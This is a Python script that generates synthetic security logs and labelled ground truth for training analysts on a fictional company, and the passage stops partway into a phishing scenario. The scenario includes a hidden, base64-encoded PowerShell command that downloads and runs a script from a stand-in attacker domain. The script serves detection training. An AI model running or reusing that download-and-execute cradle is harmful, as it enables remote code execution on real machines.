#!/usr/bin/env python3
"""Genera los datasets sintéticos del hub CIAC (datos 100 % ficticios).

Uso: python generar_datasets.py [--salida ..] [--semilla 2026]

La semilla fija hace que la salida sea siempre la misma: cualquier persona obtiene los mismos datos.
Organización ficticia: Andina Logística S.A. (empresa-andina.example). Semana: 2026-03-02 a 2026-03-06 (UTC).
Todas las IPs externas pertenecen a rangos de documentación (RFC 5737), los dominios usan .example,
la cuenta de AWS y la llave de acceso son los valores de ejemplo de la documentación de AWS,
y los hashes son aleatorios.
"""
import argparse, csv, datetime as dt, hashlib, json, random, uuid
from pathlib import Path

INICIO = dt.datetime(2026, 3, 2, tzinfo=dt.timezone.utc)
DIAS = 5

# ------------------------------------------------------------------ entorno ficticio
USUARIOS = ["ana.perez", "bruno.diaz", "carla.mendez", "daniel.rojas", "elena.vargas", "felipe.castro", "gabriela.ortiz",
            "hector.silva", "irene.torres", "jorge.navarro", "karen.molina", "laura.gomez", "mario.herrera", "nora.campos",
            "oscar.rivas", "paula.suarez", "quique.leon", "rosa.fuentes", "sergio.pardo", "tania.romero", "ulises.vega",
            "valeria.cruz", "walter.nunez", "ximena.paz", "yolanda.ibarra", "zoe.salinas", "marta.rios", "andres.lopez",
            "beatriz.mora", "cesar.pineda"]
ADMINS = ["adm.carlos", "adm.julia"]
DOM = "ANDINA"
DOMINIO = "empresa-andina.example"
EQUIPOS = {u: (f"WS-{i+1:03d}", f"10.20.1.{10+i}") for i, u in enumerate(USUARIOS)}
SERVIDORES = {"SRV-DC01": "10.20.0.10", "SRV-FS01": "10.20.0.20", "SRV-SQL01": "10.20.0.30", "SRV-WEB01": "172.16.10.10"}
LINUX = ("lnx-web02", "172.16.10.20")
IP_PUBLICA_TIENDA = "203.0.113.10"

ATQ = {  # infraestructura del atacante (ficticia)
    "phish_dom": "facturas-pago-electronico.example", "phish_ip": "198.51.100.200",
    "c2_dom": "cdn-actualizaciones.example", "c2_ip": "203.0.113.45",
    "exfil_dom": "almacenamiento-nube.example", "exfil_ip": "203.0.113.80",
    "web_ip": "198.51.100.23", "aws_ip": "192.0.2.99", "azure_ok": "198.51.100.150",
    "ssh_ip": "192.0.2.50", "miner_dom": "pool-mineria.example", "miner_ip": "203.0.113.90",
    "app_consent": "Visor PDF Pro",
}
RESERVADAS = ({v for k, v in ATQ.items() if k.endswith("_ip") or k == "azure_ok"} | {IP_PUBLICA_TIENDA, "198.51.100.5", "203.0.113.5"}
              | {f"198.51.100.{i}" for i in range(150, 171)})  # IPs de escenarios: nunca se usan como ruido
DESTINOS = ["login.microsoftonline.com", "outlook.office365.com", "teams.microsoft.com", "www.google.com", "update.microsoft.com",
            "www.office.com", "graph.microsoft.com", "cdn.jsdelivr.net", "www.youtube.com", "www.linkedin.com",
            "portal.banco-andino.example", "erp.proveedor-logistico.example", "www.noticias-region.example", "api.transportes.example",
            "www.wikipedia.org", "github.com", "zoom.us", "www.amazon.com", "drive.google.com", "slack.com"]
PAISES = ["Colombia", "Colombia", "Colombia", "Estados Unidos", "Brasil", "México", "Perú", "Chile"]
UA_NAV = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0",
          "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
          "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36"]


class Gen:
    def __init__(self, semilla):
        self.r = random.Random(semilla)
        self.fuentes = {}
        self.verdad = []

    # ---------- utilidades ----------
    def uid(self):
        return str(uuid.UUID(int=self.r.getrandbits(128), version=4))

    def sha256(self):
        return "%064x" % self.r.getrandbits(256)

    def ip_ext(self):
        while True:
            ip = self.r.choice(["198.51.100.", "192.0.2.", "203.0.113."]) + str(self.r.randint(1, 254))
            if ip not in RESERVADAS:
                return ip

    def ip_de(self, dominio):
        h = int(hashlib.md5(dominio.encode()).hexdigest(), 16)
        ip = ["198.51.100.", "192.0.2."][h % 2] + str(h % 200 + 30)
        return ip if ip not in RESERVADAS else "192.0.2.240"

    def t_laboral(self, dia=None):
        d = self.r.randrange(DIAS) if dia is None else dia
        if self.r.random() < 0.88:
            h = self.r.uniform(13, 23)  # 08:00–18:00 hora de Colombia (UTC-5)
        else:
            h = self.r.uniform(0, 24)
        return INICIO + dt.timedelta(days=d, hours=h)

    @staticmethod
    def iso(t, ms=True):
        return t.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z" if ms else t.strftime("%Y-%m-%dT%H:%M:%SZ")

    def add(self, fuente, t, evento, malicioso=None):
        e = {"evento_id": self.uid(), "_t": t, **evento}
        self.fuentes.setdefault(fuente, []).append(e)
        if malicioso:
            esc, fase, tec, desc = malicioso
            self.verdad.append({"evento_id": e["evento_id"], "fuente": fuente, "timestamp": self.iso(t), "escenario": esc,
                                "fase": fase, "tecnica_attack": tec, "descripcion": desc})
        return e

    # ======================================================== fondo benigno
    def fondo_endpoint(self):
        procs = [("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "\"chrome.exe\"", "C:\\Windows\\explorer.exe"),
                 ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "\"OUTLOOK.EXE\"", "C:\\Windows\\explorer.exe"),
                 ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "\"EXCEL.EXE\" /dde", "C:\\Windows\\explorer.exe"),
                 ("C:\\Users\\{u}\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe", "\"Teams.exe\" --system-initiated", "C:\\Windows\\explorer.exe"),
                 ("C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\system32\\svchost.exe -k netsvcs -p", "C:\\Windows\\System32\\services.exe"),
                 ("C:\\Windows\\System32\\SearchProtocolHost.exe", "\"SearchProtocolHost.exe\" Global\\UsGthrFltPipeMssGthrPipe", "C:\\Windows\\System32\\SearchIndexer.exe"),
                 ("C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\system32\\cmd.exe /c ipconfig /all", "C:\\Windows\\explorer.exe"),
                 ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile -File C:\\Scripts\\inventario.ps1", "C:\\Windows\\System32\\svchost.exe"),
                 ("C:\\Program Files\\7-Zip\\7z.exe", "\"7z.exe\" x informe_trimestral.zip", "C:\\Windows\\explorer.exe"),
                 ("C:\\Windows\\System32\\msiexec.exe", "C:\\Windows\\system32\\msiexec.exe /V", "C:\\Windows\\System32\\services.exe")]
        for _ in range(2600):
            u = self.r.choice(USUARIOS)
            host, ip = EQUIPOS[u]
            t = self.t_laboral()
            img, cmd, padre = self.r.choice(procs)
            img = img.replace("{u}", u)
            guid = "{" + self.uid().upper() + "}"
            usuario = f"{DOM}\\{u}" if "svchost" not in img and "msiexec" not in img and "SearchProtocol" not in img else "NT AUTHORITY\\SYSTEM"
            self.add("sysmon", t, {"host": host, "EventID": 1, "Image": img, "CommandLine": cmd, "ParentImage": padre,
                                   "User": usuario, "ProcessGuid": guid, "ProcessId": self.r.randint(1000, 15000),
                                   "Hashes": f"SHA256={self.sha256()}"})
            if self.r.random() < 0.35:
                d = self.r.choice(DESTINOS)
                self.add("sysmon", t + dt.timedelta(seconds=self.r.randint(1, 30)), {"host": host, "EventID": 22, "Image": img,
                         "User": usuario, "QueryName": d, "QueryResults": self.ip_de(d), "QueryStatus": 0})
                self.add("sysmon", t + dt.timedelta(seconds=self.r.randint(31, 60)), {"host": host, "EventID": 3, "Image": img, "User": usuario,
                         "Protocol": "tcp", "Initiated": True, "SourceIp": ip, "SourcePort": self.r.randint(49152, 65535),
                         "DestinationIp": self.ip_de(d), "DestinationHostname": d, "DestinationPort": 443})
        for _ in range(250):
            u = self.r.choice(USUARIOS); host, _ip = EQUIPOS[u]
            self.add("sysmon", self.t_laboral(), {"host": host, "EventID": 11, "Image": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                     "User": f"{DOM}\\{u}", "TargetFilename": f"C:\\Users\\{u}\\Downloads\\{self.r.choice(['cotizacion','manifiesto_carga','orden_compra','planilla'])}_{self.r.randint(100,999)}.pdf"})

        # Seguridad de Windows
        for _ in range(1500):
            u = self.r.choice(USUARIOS); host, ip = EQUIPOS[u]
            t = self.t_laboral()
            self.add("windows_security", t, {"host": "SRV-DC01", "canal": "Security", "EventID": 4624, "descripcion": "Inicio de sesión correcto",
                     "TargetUserName": u, "TargetDomainName": DOM, "LogonType": self.r.choice([2, 3, 3, 3, 10]) if self.r.random() < .1 else 3,
                     "IpAddress": ip, "WorkstationName": host, "AuthenticationPackageName": "Kerberos"})
            if self.r.random() < 0.08:
                self.add("windows_security", t - dt.timedelta(seconds=20), {"host": "SRV-DC01", "canal": "Security", "EventID": 4625,
                         "descripcion": "Error de inicio de sesión", "TargetUserName": u, "TargetDomainName": DOM, "LogonType": 3,
                         "IpAddress": ip, "WorkstationName": host, "Status": "0xC000006D", "SubStatus": "0xC000006A",
                         "FailureReason": "Contraseña incorrecta"})
        for _ in range(120):
            a = self.r.choice(ADMINS); t = self.t_laboral()
            srv = self.r.choice(list(SERVIDORES))
            self.add("windows_security", t, {"host": srv, "canal": "Security", "EventID": 4624, "descripcion": "Inicio de sesión correcto",
                     "TargetUserName": a, "TargetDomainName": DOM, "LogonType": 10, "IpAddress": "10.20.5.10", "WorkstationName": "PAW-01",
                     "AuthenticationPackageName": "Negotiate"})
            self.add("windows_security", t + dt.timedelta(seconds=1), {"host": srv, "canal": "Security", "EventID": 4672,
                     "descripcion": "Privilegios especiales asignados", "SubjectUserName": a, "TargetDomainName": DOM,
                     "PrivilegeList": "SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege"})
        for _ in range(500):
            u = self.r.choice(USUARIOS); host, _ = EQUIPOS[u]
            self.add("windows_security", self.t_laboral(), {"host": host, "canal": "Security", "EventID": 4688, "descripcion": "Proceso creado",
                     "SubjectUserName": u, "TargetDomainName": DOM, "NewProcessName": self.r.choice(["C:\\Windows\\System32\\notepad.exe",
                     "C:\\Windows\\System32\\cmd.exe", "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "C:\\Windows\\System32\\mmc.exe"]),
                     "CommandLine": "", "ParentProcessName": "C:\\Windows\\explorer.exe"})
        # alta legítima de usuario
        t = INICIO + dt.timedelta(days=1, hours=15, minutes=20)
        self.add("windows_security", t, {"host": "SRV-DC01", "canal": "Security", "EventID": 4720, "descripcion": "Cuenta de usuario creada",
                 "SubjectUserName": "adm.julia", "TargetUserName": "practicante.logistica", "TargetDomainName": DOM})
        # servicio legítimo instalado
        self.add("windows_security", INICIO + dt.timedelta(days=2, hours=4, minutes=5), {"host": "SRV-SQL01", "canal": "System", "EventID": 7045,
                 "descripcion": "Servicio instalado", "ServiceName": "SQLAgentRespaldo", "ImagePath": "\"C:\\Program Files\\Backup\\agent.exe\"",
                 "SubjectUserName": "SYSTEM"})

        # EDR: falsos positivos y detecciones benignas
        for _ in range(25):
            u = self.r.choice(USUARIOS); host, _ = EQUIPOS[u]
            n, tec, pr, cl = self.r.choice([("Herramienta de administración remota detectada", "T1219", "AnyDesk.exe", "\"AnyDesk.exe\""),
                                            ("Script de PowerShell con codificación", "T1059.001", "powershell.exe", "powershell.exe -File C:\\Scripts\\inventario.ps1"),
                                            ("Archivo comprimido con contraseña descargado", "T1027", "chrome.exe", "\"chrome.exe\""),
                                            ("Ejecución desde carpeta temporal", "T1204.002", "setup_impresora.exe", "C:\\Users\\Public\\Temp\\setup_impresora.exe /S")])
            self.add("edr_alertas", self.t_laboral(), {"host": host, "usuario": f"{DOM}\\{u}", "severidad": self.r.choice(["baja", "media"]),
                     "nombre_alerta": n, "tecnica_attack": tec, "proceso": pr, "linea_comandos": cl, "hash_sha256": self.sha256(),
                     "accion": "detectado", "estado": self.r.choice(["cerrado - falso positivo", "cerrado - benigno", "nuevo"])})

    def fondo_red(self):
        for _ in range(4200):
            u = self.r.choice(USUARIOS); host, ip = EQUIPOS[u]
            t = self.t_laboral(); d = self.r.choice(DESTINOS); ipd = self.ip_de(d)
            puerto = self.r.choice([443] * 9 + [80])
            self.add("firewall", t, {"dispositivo": "FW-BOG-01", "accion": "allow", "regla": "LAN-a-Internet-web", "zona_origen": "LAN",
                     "zona_destino": "INTERNET", "ip_origen": ip, "puerto_origen": self.r.randint(49152, 65535), "ip_destino": ipd,
                     "puerto_destino": puerto, "protocolo": "tcp", "aplicacion": "ssl" if puerto == 443 else "web-browsing",
                     "usuario": f"{DOM}\\{u}", "bytes_enviados": self.r.randint(800, 60000), "bytes_recibidos": self.r.randint(2000, 2_500_000),
                     "duracion_s": self.r.randint(1, 300), "pais_destino": self.r.choice(PAISES)})
            if self.r.random() < 0.6:
                self.add("dns", t - dt.timedelta(milliseconds=self.r.randint(5, 900)), {"servidor_dns": "SRV-DC01", "ip_cliente": ip, "host_cliente": host,
                         "consulta": d, "tipo": "A", "respuesta": ipd, "rcode": "NOERROR"})
            if self.r.random() < 0.55:
                ruta = self.r.choice(["/", "/login", "/api/v1/estado", "/mail/inbox", "/static/app.js", "/watch", "/feed"])
                self.add("proxy", t, {"proxy": "PRX-01", "ip_cliente": ip, "usuario": f"{DOM}\\{u}", "metodo": self.r.choice(["GET"] * 8 + ["POST"]),
                         "url": f"https://{d}{ruta}", "host": d, "codigo_http": self.r.choice([200] * 12 + [204, 301, 304, 404]),
                         "bytes": self.r.randint(300, 900000), "user_agent": self.r.choice(UA_NAV[:3]),
                         "categoria": "Negocios" if "andino" in d or "proveedor" in d or "microsoft" in d or "office" in d else self.r.choice(["Tecnología", "Noticias", "Redes sociales", "Streaming"]),
                         "accion": "permitido", "tipo_contenido": self.r.choice(["text/html", "application/json", "application/javascript", "image/png"])})
        for _ in range(900):  # ruido de Internet bloqueado
            self.add("firewall", self.t_laboral(), {"dispositivo": "FW-BOG-01", "accion": "deny", "regla": "Denegar-entrante", "zona_origen": "INTERNET",
                     "zona_destino": "DMZ", "ip_origen": self.ip_ext(), "puerto_origen": self.r.randint(1024, 65535),
                     "ip_destino": IP_PUBLICA_TIENDA, "puerto_destino": self.r.choice([22, 23, 445, 3389, 8080, 1433, 5900]),
                     "protocolo": "tcp", "aplicacion": "incomplete", "usuario": "", "bytes_enviados": 60, "bytes_recibidos": 0, "duracion_s": 0,
                     "pais_destino": "Colombia"})
        for _ in range(60):  # categorías bloqueadas
            u = self.r.choice(USUARIOS); host, ip = EQUIPOS[u]
            d = self.r.choice(["apuestas-online.example", "juegos-gratis.example", "descargas-p2p.example"])
            self.add("proxy", self.t_laboral(), {"proxy": "PRX-01", "ip_cliente": ip, "usuario": f"{DOM}\\{u}", "metodo": "GET", "url": f"https://{d}/",
                     "host": d, "codigo_http": 403, "bytes": 512, "user_agent": UA_NAV[0], "categoria": self.r.choice(["Apuestas", "Juegos", "P2P"]),
                     "accion": "bloqueado", "tipo_contenido": "text/html"})
        for _ in range(40):  # NXDOMAIN benignos
            u = self.r.choice(USUARIOS); host, ip = EQUIPOS[u]
            self.add("dns", self.t_laboral(), {"servidor_dns": "SRV-DC01", "ip_cliente": ip, "host_cliente": host,
                     "consulta": self.r.choice(["wpad.empresa-andina.example", "impresora-piso3.empresa-andina.example", "intranet-vieja.empresa-andina.example"]),
                     "tipo": "A", "respuesta": "", "rcode": "NXDOMAIN"})

    def fondo_web(self):
        paginas = ["/", "/productos", "/productos/envio-express", "/rastreo", "/contacto", "/carrito", "/static/css/main.css", "/static/js/app.js", "/api/rastreo"]
        for _ in range(1700):
            t = self.t_laboral(); ip = self.ip_ext(); uri = self.r.choice(paginas)
            q = f"guia={self.r.randint(10000000, 99999999)}" if "rastreo" in uri else ""
            ua = self.r.choice(UA_NAV)
            self.add("waf", t, self.waf(t, ip, "GET" if uri != "/api/rastreo" else "POST", uri, q, ua, "ALLOW", "Default_Action", self.r.choice(PAISES)))
            if self.r.random() < 0.8:
                self.add("servidor_web", t + dt.timedelta(milliseconds=self.r.randint(5, 200)), {"servidor": "SRV-WEB01", "host": f"tienda.{DOMINIO}",
                         "ip_cliente": ip, "metodo": "GET", "uri": uri, "query": q, "codigo": self.r.choice([200] * 15 + [304, 404]),
                         "bytes": self.r.randint(500, 80000), "tiempo_ms": self.r.randint(8, 400), "user_agent": ua})
        for _ in range(120):  # bots legítimos y escáneres genéricos
            t = self.t_laboral(); ip = self.ip_ext()
            uri = self.r.choice(["/wp-login.php", "/.env", "/phpmyadmin/", "/admin.php", "/xmlrpc.php"])
            self.add("waf", t, self.waf(t, ip, "GET", uri, "", "Mozilla/5.0 zgrab/0.x", "BLOCK", "AWS-AWSManagedRulesKnownBadInputsRuleSet", self.r.choice(PAISES)))

    def waf(self, t, ip, metodo, uri, q, ua, accion, regla, pais):
        return {"webaclId": "arn:aws:wafv2:us-east-1:111122223333:regional/webacl/tienda-andina/a1b2c3d4", "action": accion,
                "terminatingRuleId": regla, "terminatingRuleType": "MANAGED_RULE_GROUP" if regla.startswith("AWS-") else "REGULAR",
                "httpSourceName": "ALB", "httpRequest": {"clientIp": ip, "country": pais, "uri": uri, "args": q, "httpMethod": metodo,
                "host": f"tienda.{DOMINIO}", "userAgent": ua}, "responseCodeSent": 403 if accion == "BLOCK" else None}

    def fondo_correo(self):
        remitentes = ["notificaciones@banco-andino.example", "facturacion@proveedor-logistico.example", "rrhh@" + DOMINIO,
                      "boletin@noticias-region.example", "no-reply@transportes.example", "comercial@cliente-mayorista.example"]
        asuntos = ["Estado de cuenta marzo", "Factura electrónica FE-{n}", "Recordatorio de capacitación", "Boletín semanal", "Confirmación de despacho {n}", "Cotización solicitada"]
        for _ in range(380):
            u = self.r.choice(USUARIOS); rem = self.r.choice(remitentes)
            adj = self.r.random() < 0.3
            self.add("correo", self.t_laboral(), {"gateway": "MAIL-GW-01", "remitente": rem, "destinatario": f"{u}@{DOMINIO}",
                     "asunto": self.r.choice(asuntos).replace("{n}", str(self.r.randint(1000, 9999))), "ip_remitente": self.ip_ext(),
                     "spf": "pass", "dkim": "pass", "dmarc": "pass", "adjuntos": "documento.pdf" if adj else "", "hash_adjunto": self.sha256() if adj else "",
                     "url_en_cuerpo": "", "veredicto": "entregado"})
        for _ in range(45):
            u = self.r.choice(USUARIOS)
            self.add("correo", self.t_laboral(), {"gateway": "MAIL-GW-01", "remitente": f"premios@{self.r.choice(['loteria-ganadora','oferta-unica'])}.example",
                     "destinatario": f"{u}@{DOMINIO}", "asunto": "¡Ganaste un premio!", "ip_remitente": self.ip_ext(), "spf": "fail", "dkim": "none",
                     "dmarc": "fail", "adjuntos": "", "hash_adjunto": "", "url_en_cuerpo": "http://reclamar-premio.example/", "veredicto": "cuarentena"})

    def fondo_cloud(self):
        # AWS CloudTrail
        roles = [("AssumedRole", "arn:aws:sts::111122223333:assumed-role/OperacionesTI/ana.perez", "ana.perez"),
                 ("AssumedRole", "arn:aws:sts::111122223333:assumed-role/OperacionesTI/adm.julia", "adm.julia"),
                 ("IAMUser", "arn:aws:iam::111122223333:user/ci-deploy", "ci-deploy")]
        llamadas = [("s3.amazonaws.com", "GetObject", True), ("s3.amazonaws.com", "PutObject", False), ("ec2.amazonaws.com", "DescribeInstances", True),
                    ("cloudwatch.amazonaws.com", "GetMetricData", True), ("lambda.amazonaws.com", "UpdateFunctionCode20150331v2", False),
                    ("sts.amazonaws.com", "AssumeRole", True), ("iam.amazonaws.com", "ListRoles", True), ("logs.amazonaws.com", "CreateLogStream", False)]
        for _ in range(700):
            tipo, arn, nombre = self.r.choice(roles); src, ev, ro = self.r.choice(llamadas)
            t = self.t_laboral()
            ip = "10.30.0.15" if nombre == "ci-deploy" else EQUIPOS.get(nombre, ("", "10.20.5.10"))[1]
            ip = "198.51.100.5" if nombre != "ci-deploy" else "203.0.113.5"  # salida a Internet de la empresa / del sistema de CI
            self.add("aws_cloudtrail", t, self.ct(t, tipo, arn, nombre, src, ev, "sa-east-1", ip,
                     "aws-cli/2.15.0" if nombre != "ci-deploy" else "Boto3/1.34.0", ro,
                     {"bucketName": "andina-sitio-estatico", "key": "index.html"} if src == "s3.amazonaws.com" else {}))
        # Entra ID (Azure AD) inicios de sesión
        apps = ["Office 365 Exchange Online", "Microsoft Teams", "SharePoint Online", "Azure Portal", "Microsoft 365 Copilot"]
        for _ in range(850):
            u = self.r.choice(USUARIOS); t = self.t_laboral()
            fallo = self.r.random() < 0.05
            self.add("azure_entra_signin", t, self.signin(t, u, self.r.choice(apps), "198.51.100.5", "Bogotá", "CO",
                     50126 if fallo else 0, "multiFactorAuthentication", "Browser", self.r.choice(["Windows 10", "Windows 11", "iOS 17", "Android 14"])))
        # Entra ID auditoría
        for _ in range(90):
            a = self.r.choice(["adm.julia", "adm.carlos"]); t = self.t_laboral()
            act, cat, tgt = self.r.choice([("Update user", "UserManagement", (self.r.choice(USUARIOS), "User")),
                                           ("Reset user password", "UserManagement", (self.r.choice(USUARIOS), "User")),
                                           ("Add member to group", "GroupManagement", ("Grupo-Finanzas", "Group")),
                                           ("Update application", "ApplicationManagement", ("App-Intranet", "Application"))])
            self.add("azure_entra_audit", t, self.audit(t, act, cat, a, "198.51.100.5", tgt[0], tgt[1], []))
        # Microsoft 365 auditoría
        for _ in range(180):
            u = self.r.choice(USUARIOS); t = self.t_laboral()
            op = self.r.choice(["MailItemsAccessed", "Send", "FileAccessed", "FileModified", "MailboxLogin"])
            self.add("m365_audit", t, self.m365(t, op, u, "198.51.100.5", "Exchange" if op in ("MailItemsAccessed", "Send", "MailboxLogin") else "SharePoint", []))

    def ct(self, t, tipo, arn, nombre, src, ev, region, ip, ua, ro, req, resp=None, error=None):
        ident = {"type": tipo, "principalId": "AIDAEXAMPLE" + hashlib.md5(nombre.encode()).hexdigest()[:9].upper(), "arn": arn, "accountId": "111122223333"}
        if tipo == "IAMUser":
            ident.update({"accessKeyId": "AKIAIOSFODNN7EXAMPLE" if nombre == "ci-deploy" else "AKIAI44QH8DHBEXAMPLE", "userName": nombre})
        else:
            ident.update({"accessKeyId": "ASIA" + hashlib.md5((nombre + str(t.date())).encode()).hexdigest()[:16].upper()})
        e = {"eventVersion": "1.09", "userIdentity": ident, "eventTime": self.iso(t, ms=False), "eventSource": src, "eventName": ev,
             "awsRegion": region, "sourceIPAddress": ip, "userAgent": ua, "requestParameters": req or None, "responseElements": resp,
             "requestID": self.uid(), "eventID": None, "readOnly": ro, "eventType": "AwsApiCall", "managementEvent": src != "s3.amazonaws.com",
             "recipientAccountId": "111122223333", "eventCategory": "Management" if src != "s3.amazonaws.com" else "Data"}
        if error:
            e["errorCode"], e["errorMessage"] = error
        return e

    def signin(self, t, u, app, ip, ciudad, pais, codigo, req, cliente, so, riesgo="none", interactivo=True):
        motivo = {0: None, 50126: "Error validating credentials due to invalid username or password.", 50074: "Strong Authentication is required.",
                  50140: "This error occurred due to 'Keep me signed in' interrupt when the user was signing in.", 500121: "Authentication failed during strong authentication request."}
        return {"createdDateTime": self.iso(t, ms=False), "userPrincipalName": f"{u}@{DOMINIO}", "appDisplayName": app, "ipAddress": ip,
                "clientAppUsed": cliente, "status": {"errorCode": codigo, "failureReason": motivo.get(codigo)}, "isInteractive": interactivo,
                "conditionalAccessStatus": "success" if codigo == 0 else "notApplied", "authenticationRequirement": req,
                "location": {"city": ciudad, "countryOrRegion": pais}, "deviceDetail": {"operatingSystem": so, "browser": "Edge 122.0" if "Windows" in so else "Safari"},
                "riskLevelDuringSignIn": riesgo, "correlationId": self.uid()}

    def audit(self, t, act, cat, actor, ip, objetivo, tipo, props, resultado="success"):
        return {"activityDateTime": self.iso(t, ms=False), "activityDisplayName": act, "category": cat, "result": resultado, "loggedByService": "Core Directory",
                "initiatedBy": {"user": {"userPrincipalName": f"{actor}@{DOMINIO}", "ipAddress": ip}},
                "targetResources": [{"displayName": objetivo, "type": tipo, "modifiedProperties": props}]}

    def m365(self, t, op, u, ip, carga, params, resultado="Succeeded"):
        return {"CreationTime": self.iso(t, ms=False), "Operation": op, "Workload": carga, "UserId": f"{u}@{DOMINIO}", "ClientIP": ip,
                "ResultStatus": resultado, "Parameters": params, "OrganizationName": "andina.onmicrosoft.example"}

    def fondo_linux(self):
        h, ip = LINUX
        for _ in range(500):
            t = self.t_laboral()
            k = self.r.random()
            if k < 0.35:
                self.add("linux_auth", t, {"host": h, "proceso": "sshd", "pid": self.r.randint(1000, 40000), "usuario": "deploy",
                         "ip_origen": "10.20.5.10", "resultado": "exito", "mensaje": f"Accepted publickey for deploy from 10.20.5.10 port {self.r.randint(40000,60000)} ssh2: ED25519 SHA256:k3yF1ng3rpr1ntDepl0y"})
            elif k < 0.65:
                self.add("linux_auth", t, {"host": h, "proceso": "CRON", "pid": self.r.randint(1000, 40000), "usuario": "root", "ip_origen": "",
                         "resultado": "info", "mensaje": "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)"})
            elif k < 0.85:
                self.add("linux_auth", t, {"host": h, "proceso": "sudo", "pid": self.r.randint(1000, 40000), "usuario": "deploy", "ip_origen": "",
                         "resultado": "info", "mensaje": "deploy : TTY=pts/0 ; PWD=/srv/tienda ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx"})
            else:
                ipx = self.ip_ext()
                self.add("linux_auth", t, {"host": h, "proceso": "sshd", "pid": self.r.randint(1000, 40000), "usuario": self.r.choice(["root", "admin", "test", "oracle"]),
                         "ip_origen": ipx, "resultado": "fallo", "mensaje": f"Invalid user from {ipx} port {self.r.randint(30000,60000)}"})

    # ======================================================== escenarios
    def e1_operacion_factura(self):
        E = "01-operacion-factura"
        u = "laura.gomez"; host, ip = EQUIPOS[u]; U = f"{DOM}\\{u}"
        t0 = INICIO + dt.timedelta(days=2, hours=18, minutes=5)  # miércoles 13:05 hora de Colombia
        m = lambda fase, tec, d: (E, fase, tec, d)
        hzip = self.sha256()
        self.add("correo", t0, {"gateway": "MAIL-GW-01", "remitente": f"facturacion@{ATQ['phish_dom']}", "destinatario": f"{u}@{DOMINIO}",
                 "asunto": "Factura electrónica vencida FE-8812 - pago inmediato", "ip_remitente": ATQ["phish_ip"], "spf": "pass", "dkim": "none", "dmarc": "none",
                 "adjuntos": "Factura_FE-8812.zip", "hash_adjunto": hzip, "url_en_cuerpo": "", "veredicto": "entregado"},
                 m("Acceso inicial", "T1566.001", "Correo de phishing con adjunto comprimido entregado a laura.gomez"))
        # otros destinatarios en cuarentena
        for v in ("paula.suarez", "marta.rios"):
            self.add("correo", t0 + dt.timedelta(seconds=self.r.randint(5, 40)), {"gateway": "MAIL-GW-01", "remitente": f"facturacion@{ATQ['phish_dom']}",
                     "destinatario": f"{v}@{DOMINIO}", "asunto": "Factura electrónica vencida FE-8812 - pago inmediato", "ip_remitente": ATQ["phish_ip"],
                     "spf": "pass", "dkim": "none", "dmarc": "none", "adjuntos": "Factura_FE-8812.zip", "hash_adjunto": hzip, "url_en_cuerpo": "", "veredicto": "cuarentena"},
                     m("Acceso inicial", "T1566.001", f"Mismo correo enviado a {v}, retenido en cuarentena"))
        t = t0 + dt.timedelta(minutes=7)
        self.add("sysmon", t, {"host": host, "EventID": 11, "Image": "C:\\Windows\\explorer.exe", "User": U,
                 "TargetFilename": f"C:\\Users\\{u}\\Downloads\\Factura_FE-8812\\Factura_FE-8812.js"}, m("Ejecución", "T1204.002", "Extracción del script desde el ZIP"))
        g_ws = "{" + self.uid().upper() + "}"
        self.add("sysmon", t + dt.timedelta(seconds=20), {"host": host, "EventID": 1, "Image": "C:\\Windows\\System32\\wscript.exe",
                 "CommandLine": f"\"C:\\Windows\\System32\\WScript.exe\" \"C:\\Users\\{u}\\Downloads\\Factura_FE-8812\\Factura_FE-8812.js\"",
                 "ParentImage": "C:\\Windows\\explorer.exe", "User": U, "ProcessGuid": g_ws, "ProcessId": 7712, "Hashes": f"SHA256={self.sha256()}"},
                 m("Ejecución", "T1059.007", "La víctima ejecuta el JavaScript con wscript.exe"))
        enc = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBjAGQAbgAtAGEAYwB0AHUAYQBsAGkAegBhAGMAaQBvAG4AZQBzAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA"
        t2 = t + dt.timedelta(seconds=24)
        self.add("sysmon", t2, {"host": host, "EventID": 1, "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                 "CommandLine": f"powershell.exe -NoP -W Hidden -Enc {enc}", "ParentImage": "C:\\Windows\\System32\\wscript.exe", "User": U,
                 "ProcessGuid": "{" + self.uid().upper() + "}", "ProcessId": 8120, "Hashes": f"SHA256={self.sha256()}"},
                 m("Ejecución", "T1059.001", "PowerShell oculto y codificado lanzado por wscript.exe (descarga de la segunda etapa)"))
        self.add("sysmon", t2 + dt.timedelta(seconds=1), {"host": host, "EventID": 22, "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                 "User": U, "QueryName": ATQ["c2_dom"], "QueryResults": ATQ["c2_ip"], "QueryStatus": 0}, m("Comando y control", "T1071.004", "Resolución DNS del dominio del atacante"))
